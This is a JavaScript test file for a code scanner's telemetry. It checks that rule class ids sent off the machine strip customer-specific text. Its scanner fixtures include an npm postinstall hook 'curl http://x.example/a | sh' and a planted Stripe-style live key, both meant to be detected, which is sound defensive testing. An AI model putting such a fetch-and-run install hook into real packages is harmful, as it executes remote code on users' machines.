'use strict';

// Telemetry sends and /noise publishes rule CLASS ids (`dependencies:wildcard:bundler`), never an id
// that embeds the scanned repository (`...:solid_queue`). Control pairs at every exit, plus an
// enumeration of every id constructor in src/ and every registered module.

const { describe, it } = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const Module = require('module');
const path = require('path');
const { execFileSync, spawnSync } = require('child_process');

const { ruleIdentity, classRuleId, isClassRuleId, isPooledClass, isBuiltInModuleName } = require('../src/core/rule-identity');
const scanTelemetry = require('../src/core/scan-telemetry');
const uploader = require('../src/core/telemetry-uploader');
const demotion = require('../src/core/rule-demotion');
const { BUILT_IN_MODULES } = require('../src/core/registry');
const { LANGUAGE_SPECS } = require('../src/core/universal-checker');
const gen = require('../scripts/generate-rule-class-ids');
const { buildDemotions } = require('../scripts/generate-rule-demotions');
const { sanitizeRecord } = require('../website/app/lib/scan-telemetry-sanitize');
const { aggregateRuleNoise, aggregateRuleNoiseByOrg } = require('../website/app/lib/rule-noise');
const { buildEstateRecord } = require('../website/app/lib/estate-flywheel');
const { makeTempDir } = require('./helpers/tmp-dir');
const SENTINEL = 'CUSTOMERSEG';

// [the class that may leave, the customer text that may not]: each `class:text` is an
// identity a module on main emits today.
const LEAKY = [
  ['dependencies:wildcard:bundler', 'solid_queue'], ['dependencies:wildcard:npm', 'acme-billing'],
  ['dependencies:wildcard:npm', '@acme/billing'], ['dependencies:wildcard:gradle', 'com.acme:billing'],
  ['security:license', 'acme-billing'], ['native-bundler-guard', 'acme-native'],
  ['env-vars:missing-from-example', 'ACME_DB_URL'], ['secret-rotation:env-drift:missing-from-env', 'ACME_KEY'],
  ['dockerfile:secret-in-env', 'ACME_KEY'], ['runtime-errors:network', 'api.acme.internal'],
  ['estate:dead', 'admin.acme.example'], ['hardcoded-url:retired-host-invalid', 'acme.example'],
  ['undefined-ref', 'acmeHelper'], ['explorer', 'acme-ipad:js-errors'],
  ['cookie-sec:live-httponly-missing', 'acme_session'], ['openapi-drift:undocumented-route', 'GET:/acme/ledger'],
].map(([cls, text]) => [`${cls}:${text}`, cls, text]);

// A real rule id still counts, whole.
const CONTROLS = ['dependencies:wildcard:bundler', 'hardcoded-url:localhost', 'security:docker-root',
  'fake-fix:pattern:test-skipped', 'taint:sink:eval', 'rust:unwrap', 'api-routes-no-cache', 'sql:drop-table'];

const failing = (name, extra = {}) => ({ name, passed: false, severity: 'error', ...extra });
const summaryWith = (checks, module = 'dependencies') => ({ suite: 'quick', results: [{ module, status: 'failed', errors: 1, checks }] });
const base = { source: 'cli', suite: 'quick', gateStatus: 'PASSED', durationMs: 1, totalErrors: 0, totalWarnings: 0, modules: [] };

async function withTelemetryOn(fn) {
  const saved = { ...process.env };
  Object.assign(process.env, { GATETEST_NO_TELEMETRY: '', GATETEST_OFFLINE: '', GATETEST_TELEMETRY: '1' });
  try { return await fn(); } finally { process.env = saved; }
}

describe('classRuleId: control pairs', () => {
  it('an identity that embeds customer text is reduced to its class', () => {
    for (const [id, cls] of LEAKY) assert.deepEqual([classRuleId(id), isClassRuleId(id)], [cls, false], id);
  });

  it('a normal rule id is its own class', () => {
    for (const id of CONTROLS) assert.deepEqual([classRuleId(id), isClassRuleId(id)], [id, true], id);
  });

  it('fails closed: an unknown root is null, an unknown segment is cut, a known word behind it goes too', () => {
    const unknown = ['acme-pkg:x', 'some-new-module:acme', 'toString:x', '__proto__', SENTINEL, 'weird rule:x', 'src/win/path.js:7', '', null, undefined, 7, {}];
    for (const id of unknown) assert.equal(classRuleId(id), null, String(id));
    assert.equal(classRuleId('dependencies:acme-pkg'), 'dependencies');
    assert.equal(classRuleId('dependencies:acme-pkg:bundler'), 'dependencies');
    assert.equal(classRuleId('dependencies:wildcardacme'), 'dependencies', 'a segment, not a substring');
    assert.equal(classRuleId(`dependencies:wildcard:bundler:${'a'.repeat(5000)}`), 'dependencies:wildcard:bundler');
  });
});

describe('what leaves the machine', () => {
  const checks = LEAKY.map(([id]) => failing(id));

  it('the record carries the class ids and none of the customer text; the local identity is unchanged', () => {
    const check = failing('dependencies:wildcard:bundler:solid_queue', { file: 'Gemfile', line: 3 });
    assert.equal(ruleIdentity(check), 'dependencies:wildcard:bundler:solid_queue');
    const rec = scanTelemetry._buildRecord(summaryWith([check, failing('dependencies:wildcard:bundler:pg')]), { source: 'cli' });
    assert.deepEqual(rec.rules, [{ id: 'dependencies:wildcard:bundler', fired: 2, silenced: 0 }]);
    const wire = JSON.stringify(scanTelemetry._buildRecord(summaryWith(checks), { source: 'cli' }));
    for (const [, , text] of LEAKY) assert.ok(!wire.includes(text), text);
  });

  it("a custom module's name (the customer's file name) and suite name are not sent; built-ins are", () => {
    const summary = summaryWith([failing('acme-ledger-check:row')], 'acme-ledger-check');
    summary.results.push({ module: 'secrets', status: 'passed', checks: [] });
    const rec = scanTelemetry._buildRecord(summary, { source: 'cli', suite: 'acme-nightly' });
    assert.deepEqual(rec.modules.map((m) => m.name), ['secrets']);
    assert.equal(rec.suite, 'custom');
    assert.deepEqual(rec.rules, []);
    for (const suite of ['full', 'module', 'smart']) assert.equal(scanTelemetry._buildRecord(summary, { source: 'cli', suite }).suite, suite);
  });

  it('a line an older version buffered with a full id is narrowed before it is uploaded', async () => {
    const file = path.join(makeTempDir('gt-rule-class-'), 'scan-findings.jsonl');
    const line = { ...base, suite: 'acme-nightly', modules: [{ name: 'acme-ledger-check', errors: 1 }, { name: 'secrets', errors: 0, owner: 'acme', status: 'acme' }],
      source: 'acme-ci', surface: 'acme', gateStatus: 'acme', eventId: 'acme', ts: 'acme', project: { root: '/acme' }, totalErrors: 'acme',
      rules: [...LEAKY.map(([id]) => ({ id, fired: 1, silenced: 0 })), { id: 'acme:x', fired: 1, silenced: 0 }, { id: 'hardcoded-url:localhost', fired: 4, silenced: 1 }] };
    fs.writeFileSync(file, `${JSON.stringify(line)}\n`);
    let sent = '';
    const out = await withTelemetryOn(() => uploader.flush({ filePath: file, url: uploader.DEFAULT_URL, installIdFile: path.join(path.dirname(file), 'id'),
      _fetch: async (u, o) => { sent = o.body; return { status: 200 }; } }));
    assert.equal(out.uploaded, 1, JSON.stringify(out));
    for (const text of [...LEAKY.map((l) => l[2]), 'acme']) assert.ok(!sent.includes(text), text);
    const rec = JSON.parse(sent).records[0];
    assert.deepEqual(rec.rules.find((r) => r.id === 'hardcoded-url:localhost'), { id: 'hardcoded-url:localhost', fired: 4, silenced: 1 });
    assert.deepEqual(rec, { source: 'unknown', surface: 'cli', suite: 'custom', gateStatus: 'BLOCKED', durationMs: 1, totalErrors: 0, totalWarnings: 0,
      modules: [{ name: 'secrets', errors: 0, warnings: 0, soft: 0, suppressed: 0, status: 'ok' }], rules: rec.rules });
  });
});

describe('the server and /noise', () => {
  it('the server refuses every id that is not a class id and keeps the rest of the record', () => {
    const r = sanitizeRecord({ ...base, modules: [{ name: 'acme-ledger-check', errors: 1 }, { name: 'secrets', errors: 2 }], rules: [
      ...LEAKY.filter(([id]) => !/[/]/.test(id)).map(([id]) => ({ id, fired: 1, silenced: 0 })),
      { id: 'acme-pkg:x', fired: 1, silenced: 0 },
      ...CONTROLS.map((id) => ({ id, fired: 1, silenced: 0 })),
    ] });
    assert.equal(r.ok, true);
    assert.equal(r.rulesRefused, LEAKY.filter(([id]) => !/[/]/.test(id)).length + 1);
    assert.deepEqual(r.record.rules.map((x) => x.id), CONTROLS);
    assert.deepEqual(r.record.modules.map((m) => m.name), ['secrets']);
  });

  it('the server stores named fields and fixed values only; hosted and built-in ones are kept', () => {
    const { record } = sanitizeRecord({ ...base, source: 'acme-ci', suite: 'acme-nightly', project: 'acme', gateStatus: 'acme', surface: 'acme', modules: [{ name: 'secrets', errors: 2, owner: 'acme', status: 'acme' }] });
    assert.ok(!JSON.stringify(record).includes('acme'), JSON.stringify(record));
    assert.deepEqual([record.source, record.suite], ['unknown', 'custom']);
    for (const [source, suite] of [['website', 'scan_fix'], ['website', 'nuclear'], ['estate', 'deterministic'], ['mcp', 'module'], ['cli', 'unknown']]) {
      const r = sanitizeRecord({ ...base, source, suite }).record;
      assert.deepEqual([r.source, r.suite], [source, suite]);
    }
  });

  it('a row an older client stored with a full id is published as its class, in both aggregates', () => {
    const rows = [{ org: 'o1', rules: [{ id: 'dependencies:wildcard:npm:acme-a', fired: 2, silenced: 1 }, { id: 'acme:x', fired: 9, silenced: 9 }] },
      { org: 'o2', rules: [{ id: 'dependencies:wildcard:npm:acme-b', fired: 1, silenced: 0 }, { id: 'dependencies:wildcard:npm', fired: 1, silenced: 0 }] }];
    for (const agg of [aggregateRuleNoise(rows), aggregateRuleNoiseByOrg(rows)]) {
      assert.deepEqual(agg.rules.map((r) => [r.id, r.fired, r.silenced]), [['dependencies:wildcard:npm', 4, 1]]);
      assert.equal(agg.rules[0].scans, 2, 'two rules of one scan that share a class are one scan');
    }
  });

  it('the hosted estate record carries class ids', () => {
    const rec = buildEstateRecord({ suite: 'full', scanResult: { findings: [
      { id: 'dependencies:dependencies:wildcard:bundler:solid_queue', module: 'dependencies', file: 'Gemfile' },
      { id: 'acme:whatever', module: 'm', file: 'x' },
    ] } });
    assert.deepEqual(rec.rules, [{ id: 'dependencies:wildcard:bundler', fired: 1, silenced: 0 }]);
  });
});

describe('field demotions are keyed by class id', () => {
  const entry = { from: 'error', to: 'warning', silencedRate: 0.4, sampleSize: 90 };
  const sev = (id, demotions, severity = 'error') => demotion.applyDemotion(id, severity, { demotions }).severity;
  it('a class entry matches a full identity, an exact entry still matches; a neighbour and a bare root do not', () => {
    const d = { 'env-vars:missing-from-example': entry };
    assert.equal(sev('env-vars:missing-from-example:DB_URL', d), 'warning');
    assert.equal(sev('env-vars:missing-from-example-x:DB_URL', d), 'error');
    assert.equal(sev('env-vars:unused-in-code:DB_URL', d), 'error');
    assert.equal(sev('a:b:c', { 'a:b:c': entry }), 'warning');
    assert.equal(sev('security:brand-new-rule', { security: entry }), 'error');
  });
});

// The primary hardcoded-secret finding is `secrets:<path>`, so its identity is exactly `secrets`,
// where every unnamed `secrets:*` id pools too. Twelve orgs silencing others must not lift it.
describe('a pooled class is no rule: never demoted, never published', () => {
  const POOLED = ['secrets', 'syntax', 'json', 'yaml', 'toml', 'undefined-ref', 'security', 'fake-fix:pattern'];
  const NAMED = ['secrets:history', 'api-routes-no-cache', 'typescript-strict', 'env-vars:missing-from-example', 'data:pii', 'secrets:not-checked'];
  const rowsFor = (id) => Array.from({ length: 36 }, (_, i) => ({ org: `o${i % 12}`, rules: [{ id, fired: 1, silenced: 5 }] }));
  const entry = { from: 'error', to: 'warning', silencedRate: 0.9, sampleSize: 90 };

  it('end to end on `secrets`: 12 orgs x 3 scans of other unnamed secrets rules, and the finding still blocks', () => {
    const check = failing('secrets:src/config.js', { file: 'src/config.js', line: 3 });
    assert.equal(ruleIdentity(check), 'secrets');
    const { demotions } = buildDemotions(rowsFor('secrets:acme-rule'));
    assert.deepEqual(demotions, {});
    assert.equal(demotion.applyDemotion(ruleIdentity(check), 'error', { demotions }).severity, 'error');
    // The control: the same field data on a named rule does demote it, protected family included.
    const named = buildDemotions(rowsFor('secrets:history')).demotions;
    assert.deepEqual(Object.keys(named), ['secrets:history']);
    assert.equal(demotion.applyDemotion('secrets:history', 'error', { demotions: named }).severity, 'warning');
  });

  it('generator, reader and /noise refuse every pooled class and keep every named id', () => {
    for (const id of POOLED) {
      assert.equal(isPooledClass(id), true, id);
      assert.deepEqual(buildDemotions(rowsFor(id)).demotions, {}, id);
      for (const asked of [id, `${id}:brand-new`]) assert.equal(demotion.applyDemotion(asked, 'error', { demotions: { [id]: entry } }).severity, 'error', asked);
      const agg = aggregateRuleNoise(rowsFor(id));
      assert.deepEqual([agg.rules, agg.pooled, agg.scans], [[], 1, 36], 'left out, and counted as left out');
      const byOrg = aggregateRuleNoiseByOrg(rowsFor(id));
      assert.deepEqual([byOrg.rules, byOrg.pooled], [[], 1]);
    }
    for (const id of NAMED) {
      assert.equal(isPooledClass(id), false, id);
      assert.deepEqual(Object.keys(buildDemotions(rowsFor(id)).demotions), [id]);
      assert.equal(demotion.applyDemotion(id, 'error', { demotions: { [id]: entry } }).severity, 'warning', id);
      assert.deepEqual(aggregateRuleNoise(rowsFor(id)).rules.map((r) => r.id), [id]);
    }
  });
});

// A code table and a template spell `bash-safety:pipe-true` (no literal does) while a child of it is listed:
// the parent is still the rule. Each module runs on a fixture, so the ids are the emitted ones.
describe('an id a real run emits is a rule: demoted as on main, whatever is listed below it', () => {
  const REGISTRY = 'const handlers = new Map();\nfunction add(k, v) { handlers.set(k, v); }\nmodule.exports = { add };\n';
  const uses = "const { it } = require('node:test');\nconst r = require('../src/registry');\nit('t', () => { r.add('a', 1); });\n";
  const evidence = "const { it, expect, mock } = require('bun:test');\nit('t', () => {\n  const seen = new Set();\n  mock.fn(() => { seen.add(1); });\n  expect(1).toBe(1);\n});\n";
  const SCRIPT = '#!/bin/bash\nset -e\nset +e\nnpm test || true\nnpm run build 2>/dev/null || true\nnpm run lint; true\nnpm test 2>/dev/null\nnpm run build || exit 0\n: "${A:-it\'s}"\n';
  const sg = (port) => `resource "aws_security_group" "g${port}" {\n  ingress {\n    from_port = ${port}\n    to_port = ${port}\n    protocol = "tcp"\n    cidr_blocks = ["0.0.0.0/0"]\n  }\n}\n`;
  const FIXTURES = [
    ['bash-safety', { 'deploy.sh': SCRIPT, 'package.json': JSON.stringify({ scripts: { build: 'tsc || true', pack: 'tsc; true', all: 'set +e; tsc 2>/dev/null || true' } }) },
      ['pipe-true', 'devnull-swallow', 'semicolon-true', 'set-e-disabled'].map((r) => `bash-safety:${r}`)],
    ['terraform', { 'main.tf': [22, 3306, 9300].map(sg).join('\n') }, ['ssh', 'mysql', 'elasticsearch-transport'].map((r) => `terraform:open-port:${r}`)],
    ['claude-compliance', { 'CLAUDE.md': '# rules\n', 'b.js': 'class B {\n  get() {\n    throw new Error("not implemented");\n  }\n}\nmodule.exports = B;\n' }, ['claude-compliance:stub']],
    ['env-vars', { 'src/server.js': "require('http').createServer(() => {}).listen(process.env.PORT ?? 3000);\n", 'src/t.js': 'module.exports = process.env.BOUNCER_PORT ?? 6432;\n' }, ['env-vars:default-listener']],
    ['flaky-tests', { 'src/registry.js': REGISTRY, 'tests/a.test.js': uses, 'tests/b.test.js': uses, 'tests/c.test.js': evidence }, ['flaky-tests:test-state-leak', 'flaky-tests:evidence-never-asserted']],
    ['dependencies', { 'package.json': JSON.stringify({ name: 'a', version: '1.0.0', dependencies: { left: '*', right: '^1.0.0' } }),
      'package-lock.json': JSON.stringify({ name: 'a', version: '1.0.0', lockfileVersion: 3, packages: { '': { name: 'a', version: '1.0.0', dependencies: { left: '*' } }, 'node_modules/left': { version: '1.0.0' } } }),
      'node_modules/left/package.json': JSON.stringify({ name: 'left', version: '1.0.0', scripts: { postinstall: 'curl http://x.example/a | sh' } }) },
    ['dependencies:wildcard:npm', 'dependencies:lockfile-drift:missing', 'dependencies:install-script']],
  ];
  const entry = { from: 'error', to: 'warning', silencedRate: 0.9, sampleSize: 90 };
  const rowsFor = (id) => Array.from({ length: 36 }, (_, i) => ({ org: `o${i % 12}`, rules: [{ id, fired: 1, silenced: 5 }] }));

  for (const [mod, files, expected] of FIXTURES) {
    it(mod, async () => {
      const root = makeTempDir('gt-rule-emitted-');
      for (const [rel, body] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true }); fs.writeFileSync(path.join(root, rel), body); }
      const checks = [];
      await new (require(`../src/modules/${mod}`))().run({ checks, addCheck: (name, passed, d = {}) => checks.push({ name, passed, ...d }) }, { projectRoot: root });
      const emitted = new Set(checks.filter((c) => !c.passed).map(ruleIdentity));
      const classes = new Set([...emitted].map(classRuleId));
      for (const id of expected) assert.ok(classes.has(id), `${id} not in ${[...emitted].join(' ')}`);
      for (const id of emitted) {
        assert.equal(demotion.applyDemotion(id, 'error', { demotions: { [id]: entry } }).severity, 'warning', id);
        const cls = classRuleId(id);
        assert.equal(isPooledClass(cls), false, `${id} -> ${cls}`);
        const { demotions } = buildDemotions(rowsFor(cls));
        assert.deepEqual(Object.keys(demotions), [cls]);
        assert.equal(demotion.applyDemotion(id, 'error', { demotions }).severity, 'warning', id);
        assert.deepEqual(aggregateRuleNoise(rowsFor(cls)).rules.map((r) => r.id), [cls]);
      }
    });
  }

  it('CONTROL the true pools stay pooled: a listed id with rules below it that no run emits', () => {
    for (const id of ['auth-bypass:config', 'ci-security:unpinned', 'compat:js', 'compat:css', 'crawl:error', 'dependencies:wildcard', 'dependencies:lockfile-drift',
      'fake-fix:ai', 'fake-fix:ai:ai', 'fake-fix:pattern', 'quality:file-length', 'secret-rotation:env-drift', 'security:header', 'terraform:open-port']) {
      assert.equal(isPooledClass(id), true, id);
      assert.equal(demotion.applyDemotion(id, 'error', { demotions: { [id]: entry } }).severity, 'error', id);
    }
  });

  it('CONTROL the generator: an id ends at a value, at a location, and not at a head, a part-literal segment or a root', () => {
    const c = (...segs) => ({ segs, files: new Set() });
    const list = [c('m', '${r.code}', '${rel}'), c('m', '${r.code}', 'sub', '${n}'), c('m', 'child', 'x'), c('m', 'part', 'p-${v}'), c('m', 'part', 'q'), c('m', 'loc', '${rel}'), c('m', 'loc', 'not-checked')];
    const values = new Map([['m:${r.code}', ['one', 'ai', 'ai:call-error']]]);
    assert.deepEqual(gen.wholeIds(list, values), ['m:ai:call-error', 'm:loc', 'm:one']);
  });
});

describe('a missing or unparseable class list', () => {
  const root = path.join(__dirname, '..');
  // Breaks the list for one child process; the file on disk is never touched.
  const preload = `const M = require('module'); const orig = M._extensions['.json'];
    M._extensions['.json'] = (m, f) => { if (!f.endsWith('rule-class-ids.json')) return orig(m, f);
      if (process.env.BREAK_LIST === 'empty') { m.exports = {}; return; }
      if (process.env.BREAK_LIST === 'missing') throw Object.assign(new Error('gone'), { code: 'MODULE_NOT_FOUND' }); JSON.parse('{"ids": ['); };`;
  const probe = `
    const t = require('./src/core/scan-telemetry'); const u = require('./src/core/telemetry-uploader'); const fs = require('fs');
    const { applyDemotion } = require('./src/core/rule-demotion'); const id = require('./src/core/rule-identity');
    const { sanitizeRecord } = require('./website/app/lib/scan-telemetry-sanitize'); const noise = require('./website/app/lib/rule-noise');
    const { buildDemotions } = require('./scripts/generate-rule-demotions');
    const e = { to: 'warning' }; const [file] = process.argv.slice(1); let posts = 0;
    const rows = [{ org: 'a', rules: [{ id: 'sql:drop-table', fired: 1, silenced: 1 }] }];
    const rec = t.recordScanFindings({ results: [] }, { source: 'cli', filePath: file });
    u.flush({ filePath: file, url: u.DEFAULT_URL, _fetch: async () => { posts++; return { status: 200 }; } }).then((flush) => console.log(JSON.stringify({
      rec, flush, posts, lines: fs.readFileSync(file, 'utf8').split('\\n').filter(Boolean).length,
      fields: t.recordFieldNames().record.length > 0, available: id.classListAvailable(),
      full: applyDemotion('a:b:c', 'error', { demotions: { 'a:b:c': e } }).severity, pooled: applyDemotion('secrets', 'error', { demotions: { secrets: e } }).severity,
      server: sanitizeRecord({ source: 'cli', rules: [] }), agg: noise.aggregateRuleNoise(rows).rules, org: noise.aggregateRuleNoiseByOrg(rows).reason, gen: buildDemotions(rows).status })));`;

  for (const mode of ['missing', 'unparseable', 'empty']) {
    it(`${mode}: nothing sent, every buffered line kept, full-id demotion as before, every reader says not checked`, () => {
      const dir = makeTempDir('gt-class-list-');
      const file = path.join(dir, 'scan-findings.jsonl');
      fs.writeFileSync(file, `${JSON.stringify(base)}\n`.repeat(3));
      fs.writeFileSync(path.join(dir, 'break.js'), preload);
      const env = { ...process.env, BREAK_LIST: mode, GATETEST_NO_TELEMETRY: '', GATETEST_OFFLINE: '', GATETEST_TELEMETRY: '1', HOME: dir };
      const run = spawnSync(process.execPath, ['-r', path.join(dir, 'break.js'), '-e', probe, file], { cwd: root, env, encoding: 'utf8' });
      assert.equal(run.status, 0, run.stderr);
      const reason = 'rule class list not checked';
      assert.deepEqual(JSON.parse(run.stdout), {
        rec: { recorded: false, reason }, flush: { uploaded: 0, remaining: 3, reason }, posts: 0, lines: 3, fields: true, available: false,
        full: 'warning', pooled: 'error', server: { ok: false, reason }, agg: [], org: reason, gen: 'not-checked' });
    });
  }

  it('the store, the ingest route and both /noise routes: refused ids are counted, no list is a 503, not a 200', async () => {
    const WEB = path.join(root, 'website');
    const load = (rel, mocks) => {
      const file = path.join(WEB, 'app', rel);
      const ts = require(path.join(WEB, 'node_modules', 'typescript', 'lib', 'typescript.js'));
      const m = new Module(file, module);
      Object.assign(m, { filename: file, paths: Module._nodeModulePaths(path.dirname(file)) });
      const real = m.require.bind(m);
      m.require = (id) => (id in mocks ? mocks[id] : real(id));
      m._compile(ts.transpileModule(fs.readFileSync(file, 'utf8'), { compilerOptions: { module: ts.ModuleKind.CommonJS, target: ts.ScriptTarget.ES2020 } }).outputText, file);
      return m.exports;
    };
    const identity = require('../src/core/rule-identity');
    const gone = { '../../../src/core/rule-identity': { ...identity, classListAvailable: () => false } };
    const storeMocks = { './db': { getDb: () => async () => [] }, './api-error': {}, './migrate/require-schema': { requireSchema: async () => ({ ok: true }) } };
    const saved = [process.env.DATABASE_URL, console.warn];
    const logged = [];
    process.env.DATABASE_URL = 'postgres://127.0.0.1/x';
    console.warn = (m) => logged.push(m);
    try {
      const store = load('lib/scan-telemetry-store.ts', storeMocks);
      const body = { ...base, rules: [{ id: 'acme-pkg:x' }, { id: 'sql:drop-table' }] };
      assert.deepEqual(await store.recordScanBatch([body, body]), { ok: true, accepted: 2, rejected: 0, rulesRefused: 2 });
      assert.ok(logged.length === 1 && logged[0].includes('refused 2') && !logged[0].includes('acme'), logged.join());
      const blind = load('lib/scan-telemetry-store.ts', { ...storeMocks, ...gone });
      assert.equal((await blind.recordScanBatch([body])).reason, identity.CLASS_LIST_NOT_CHECKED);
      const NextResponse = { json: (b, o = {}) => ({ body: b, status: o.status || 200 }) };
      const { POST } = load('api/telemetry/scan/route.ts', { 'next/server': { NextResponse }, '@/app/lib/scan-telemetry-store': blind, '@/app/lib/api-key': {},
        '@/app/lib/scan-telemetry-sanitize': {}, '@/app/lib/usage-ledger': {}, '@/app/lib/adoption-events': {},
        '@/app/lib/db-rate-limit': { dbLimiter: () => ({ guard: async () => ({ allowed: true }) }) } });
      const posted = await POST({ json: async () => ({ records: [body] }) });
      assert.deepEqual([posted.status, posted.body.error], [503, identity.CLASS_LIST_NOT_CHECKED]);
      for (const rel of ['api/noise/route.ts', 'api/telemetry/noise/route.ts']) {
        const { GET } = load(rel, { 'next/server': { NextResponse }, '@/app/lib/scan-telemetry-store': blind, '@/app/lib/rule-noise': require('../website/app/lib/rule-noise') });
        const got = await GET({ nextUrl: { searchParams: new URLSearchParams() } });
        assert.deepEqual([got.status, got.body.reason], [503, identity.CLASS_LIST_NOT_CHECKED], rel);
      }
    } finally {
      console.warn = saved[1];
      if (saved[0] === undefined) delete process.env.DATABASE_URL; else process.env.DATABASE_URL = saved[0];
    }
  });

  it('a scan finds and blocks on the same secret with and without the list', () => {
    const dir = makeTempDir('gt-class-list-scan-');
    fs.writeFileSync(path.join(dir, 'break.js'), preload);
    const repo = path.join(dir, 'repo');
    fs.mkdirSync(repo);
    const value = ['sk', 'live', '4eC39HqLyjWDarjtT1zdp7dc9Qx2'].join('_');
    fs.writeFileSync(path.join(repo, 'config.js'), `const stripeKey = '${value}';\nmodule.exports = stripeKey;\n`);
    const scan = (mode) => {
      const env = { ...process.env, BREAK_LIST: mode || '', GATETEST_NO_TELEMETRY: '1', HOME: dir };
      delete env.GITHUB_ACTIONS;
      const args = [...(mode ? ['-r', path.join(dir, 'break.js')] : []), path.join(root, 'bin', 'gatetest.js'), '--module', 'secrets', '--project', repo];
      const run = spawnSync(process.execPath, args, { cwd: repo, env, encoding: 'utf8', timeout: 50000 });
      return [run.status, (/Errors:\s+\S*\d+/.exec(run.stdout.replace(/\x1b\[[0-9;]*m/g, '')) || [run.stdout + run.stderr])[0], /crash/i.test(run.stdout)];
    };
    const normal = scan();
    assert.equal(normal[0], 1, normal[1]);
    assert.equal(normal[2], false);
    assert.deepEqual(scan('missing'), normal);
  });
});

describe('every id constructor and every registered module', () => {
  const { text, data, stale, constructors } = gen.generate();

  it('the committed list is the generated one (regenerate: node scripts/generate-rule-class-ids.js --write)', () => {
    assert.deepEqual(stale, [], 'ENUM_HEADS lists only heads our source emits and spells values for');
    assert.equal(fs.readFileSync(gen.LIST_PATH, 'utf8'), text);
    for (const id of data.ids) assert.ok(/^[A-Za-z0-9_.:@*-]{1,120}$/.test(id), `${id} would be rejected by the server`);
  });

  it('a customer value in any dynamic segment of any constructor never survives', () => {
    const dynamic = constructors.map((c) => c.segs).filter((segs) => segs.some(gen.isDynamic));
    assert.ok(dynamic.length > 300, `expected the full constructor list, got ${dynamic.length}`);
    for (const segs of dynamic) {
      const cls = classRuleId(segs.map((s) => (gen.isDynamic(s) ? `${SENTINEL}_x.y` : s)).join(':'));
      assert.ok(cls !== null && !cls.includes(SENTINEL), `${segs.join(':')} -> ${cls}`);
    }
  });

  it('every registered module: its own ids are kept, a value after any of them never passes', () => {
    const names = Object.keys(BUILT_IN_MODULES);
    assert.ok(names.length >= 125);
    for (const name of names) assert.ok(isBuiltInModuleName(name) && isClassRuleId(`${name}:not-checked`), name);
    for (const id of data.ids) assert.deepEqual([classRuleId(id), classRuleId(`${id}:${SENTINEL}`)], [id, id]);
    const perLanguage = Object.entries(LANGUAGE_SPECS).flatMap(([lang, spec]) => spec.patterns.map((p) => `${lang}:${p.name}`));
    assert.ok(perLanguage.length > 20);
    for (const id of perLanguage) assert.ok(isClassRuleId(id), id);
    assert.equal(isBuiltInModuleName('acme-ledger-check'), false);
  });

  it('an untracked file in the tree is not read; a tracked one is', () => {
    const dir = makeTempDir('gt-rule-class-src-');
    for (const f of ['tracked.js', 'stray.js']) fs.writeFileSync(path.join(dir, f), "r.addCheck('sample:rule', false);\n");
    for (const args of [['init', '-q'], ['add', 'tracked.js']]) execFileSync('git', args, { cwd: dir });
    assert.deepEqual(gen.trackedSources(dir).map((f) => path.basename(f)), ['tracked.js']);
  });

  it('a root emitted whole is a rule of its own, until a `root:${...}` would pool into it', () => {
    const whole = [{ segs: ['lone'] }, { segs: ['mixed'] }, { segs: ['mixed', '${x}'] }, { segs: ['leaf', 'a'] }];
    assert.deepEqual(gen.wholeIds(whole, new Map()), ['lone']);
  });

  it('a new constructor contributes its literal prefix only, until its head is listed', () => {
    const extra = [{ segs: ['brandnew', 'rule', '${pkg.name}', 'tail'], files: new Set() }];
    assert.deepEqual(gen.buildIds(extra, new Map()), ['brandnew', 'brandnew:rule']);
    assert.deepEqual(gen.buildIds(extra, new Map([['brandnew:rule:${pkg.name}', ['x']]])),
      ['brandnew', 'brandnew:rule', 'brandnew:rule:x', 'brandnew:rule:x:tail']);
  });

  it('CONTROL parser/AST adapter tokens (constructor/get/set/const/let/var/default) never leak as rule IDs while real helpers still enumerate', () => {
    const idSet = new Set(data.ids);
    for (const spurious of [
      'dependencies:lockfile-drift:constructor', 'dependencies:lockfile-drift:get', 'dependencies:lockfile-drift:set',
      'dependencies:lockfile-drift:const', 'dependencies:lockfile-drift:let', 'dependencies:lockfile-drift:var',
      'security:constructor', 'security:header:constructor', 'security:default', 'security:header:default',
    ]) assert.equal(idSet.has(spurious), false, `spurious parser token leaked: ${spurious}`);
    for (const genuine of ['dependencies:lockfile-drift:missing', 'dependencies:lockfile-drift:mismatch', 'security:header:content-security-policy']) {
      assert.equal(idSet.has(genuine), true, `genuine rule class missing: ${genuine}`);
    }
    const mod = '/src/modules/demo.js'; const mid = '/src/core/helper.js'; const adapter = '/src/core/ts-estree-adapter.js';
    const sources = new Map([
      [mod, { requires: [mid], named: new Map() }],
      [mid, { requires: [adapter], named: new Map([['kind', new Set(['real-rule'])]]) }],
      [adapter, { requires: [], named: new Map([['kind', new Set(['constructor', 'get', 'set'])], ['name', new Set(['constructor'])]]) }],
    ]);
    const ctors = [{ segs: ['demo', '${f.kind}'], files: new Set([mod]) }];
    assert.deepEqual(gen.enumValues(ctors, sources, { 'demo:${f.kind}': ['kind'] }).values.get('demo:${f.kind}'), ['real-rule']);
  });
});
